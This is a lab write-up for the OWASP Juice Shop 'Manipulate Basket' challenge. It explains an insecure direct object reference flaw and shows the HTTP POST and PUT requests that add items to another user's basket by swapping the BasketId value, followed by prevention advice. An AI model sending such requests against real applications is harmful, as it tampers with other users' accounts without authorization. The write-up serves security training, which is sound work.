# OWASP Juice Shop — Manipulate Basket

**Challenge:** Manipulate Basket  
**Difficulty:** ★★☆☆☆  
**Category:** Broken Access Control / IDOR  
**Date Completed:** 15 December 2026  
**Status:** Solved

---

## Goal of the Challenge

Put an additional product into another user’s shopping basket.

---

## Discovered Vulnerability

The basket item creation / update endpoints accept a client-controlled `BasketId` and do not verify that the authenticated user is the owner of that basket.

```http
POST /api/BasketItems/
PUT  /api/BasketItems/{id}
```

By changing the `BasketId` value, an attacker can add products to any other user’s basket.

---

## HTTP Request Analysis

### Adding a product to another user’s basket

```http
POST /api/BasketItems/ HTTP/1.1
Host: localhost:3000
Authorization: Bearer <your_token>
Content-Type: application/json

{
  "ProductId": 1,
  "BasketId": "6",
  "quantity": 1
}
```

### Alternative (changing BasketId on an existing item)

```http
PUT /api/BasketItems/15 HTTP/1.1
...
{"BasketId": 6}
```

Server accepts the request and the product appears in the target user’s basket.

---

## Why the Payload Works

The application trusts the `BasketId` supplied by the client instead of enforcing that the basket belongs to the currently authenticated user.  
This is a classic **IDOR / Broken Access Control** vulnerability (related to the earlier “View Basket” challenge).

---

## Result of Exploitation

- A product is successfully added to another user’s shopping basket.
- Challenge **Manipulate Basket** is marked as solved.

---

## Screenshots

### Challenge solved

![Manipulate Basket solved](01-manipulate-basket-solved.png)

### Changing BasketId

![BasketId change](02-basketid-change.png)

### POST /api/BasketItems with foreign BasketId

![POST BasketItems](03-post-basketitems.png)

---

## Prevention Methods

1. Always verify ownership of the basket on the server side before adding/updating items.
2. Prefer deriving the BasketId from the authenticated user’s session instead of accepting it from the client.
3. Use opaque identifiers and proper authorization checks.
4. Log and monitor cross-user basket modifications.

---

## Key Takeaways

- Any endpoint that accepts an object ID (`BasketId`, `UserId`, `OrderId`, etc.) must enforce ownership.
- The same root cause appears in View Basket, Manipulate Basket, and many other IDOR challenges.

---

## References

- [OWASP Juice Shop – Manipulate Basket](https://pwning.owasp-juice.shop/companion-guide/latest/part2/broken-access-control.html)
- [OWASP – Insecure Direct Object References](https://owasp.org/www-community/vulnerabilities/Insecure_Direct_Object_References)
- [OWASP – Broken Access Control](https://owasp.org/Top10/A01_2021-Broken_Access_Control/)
